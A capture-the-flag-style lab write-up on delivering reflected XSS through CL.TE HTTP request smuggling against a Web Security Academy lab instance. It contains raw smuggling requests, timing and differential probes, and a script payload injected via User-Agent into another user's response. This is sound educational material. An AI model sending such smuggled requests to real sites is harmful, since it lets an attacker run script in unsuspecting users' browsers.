<h1>Exploiting HTTP Request Smuggling To Deliver Reflected XSS - FOR EDUCATIONAL PURPOSES ONLY</h1>

If an application is vulnerable to HTTP request smuggling and also contains reflected XSS, you can use a request smuggling attack to hit other users of the application.
This approach is superior to normal exploitation of reflected XSS in two ways:

<ul>
  <li>It requires no interaction with victim users. You don't need to feed them a URL and wait for them to visit it. You just smuggle a request containing the XSS payload and the next user's request that is 
    processed by the back-end server will be hit.</li>
  <li>It can be used to exploit XSS behavior in parts of the request that cannot be trivially controlled in a normal reflected XSS attack, such as HTTP request headers.</li>
</ul>

<h2>Scenario</h2>

The lab environment is vulnerable to reflected XSS in the User-Agent. The Application is also vulnerable to HTTP Desynchronization. Determine CL.TE vs TE.CL and smuggle a request that delivers a reflected XSS payload to another
user.

1. Confirm Reflected XSS in the User-Agent Header.

<img width="1412" height="635" alt="image" src="https://github.com/user-attachments/assets/a6f312c1-82ad-4174-a0fe-a610a2e80860" />

2. Verify whether front-end prefers Content-Length or Transfer-Encoding to frame request boundaries. We can use Timing Attacks to determine CL.TE vs TE.CL

[REQUEST AND RESPONSE]

```
POST / HTTP/1.1
Host: 0a220049040473f589c32c9b00040015.web-security-academy.net
Cookie: session=FkcVreIdiWiTgkUbwRdhVTvGnSogl8dT
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
abc
X
```

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 116

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Read timed out</h1></body></html>
```

3. Confirm CL.TE by testing for Differential Responses. Send the following request twice and see if you get different responses.

[REQUEST]

```
POST / HTTP/1.1
Host: 0a220049040473f589c32c9b00040015.web-security-academy.net
Cookie: session=FkcVreIdiWiTgkUbwRdhVTvGnSogl8dT
Content-Type: application/x-www-form-urlencoded
Content-Length: 181
Transfer-Encoding: chunked

0

POST /fakepath6942031337.txt HTTP/1.1
Host: 0a220049040473f589c32c9b00040015.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

[RESPONSE 1]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8410
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=ftAkPiMz1d9wu8IdtHzVr5mVEswedXZ1; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

We now have evidence that the front-end prefers Content-Length and the back-end prefers Transfer-Encoding: chunked when framing request boundaries. We were able to cause an HTTP Desynchronization and smuggle in a non-existant
path (/fakepath6942031337.tx) to our POST request, causing a 404 Not Found error.

4. Smuggle a GET request that delivers an XSS payload in the User-Agent of another user's server request. Send the following POST request.

[REQUEST]

```
POST / HTTP/1.1
Host: 0a220049040473f589c32c9b00040015.web-security-academy.net
Cookie: session=BkcVreIdiwiEgkUxwQdhVTvGnSogl7dX
Content-Type: application/x-www-form-urlencoded
Content-Length: 113
Transfer-Encoding: chunked

0

GET /post?postId=1 HTTP/1.1
User-Agent: test69420';\"/><script>alert('smuggled-xss')</script>
X-Ignored: X
```

[RESPONSE]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8410
```

[VICTIM GET REQUEST]

```
GET / HTTP/1.1
Host: 0a220049040473f589c32c9b00040015.web-security-academy.net
Cookie: session=FkcVreIdiWiTgkUbwRdhVTvGnSogl8dT
```

[XSS Successfull - HTML]

```
<input required type="hidden" name="userAgent" value="test69420"><script>alert('smuggled-xss')</script>">
<input required type="hidden" name="postId" value="1">
```

<img width="1274" height="714" alt="image" src="https://github.com/user-attachments/assets/488c4828-e1e4-4d6d-9d28-e89c72e3bccd" />
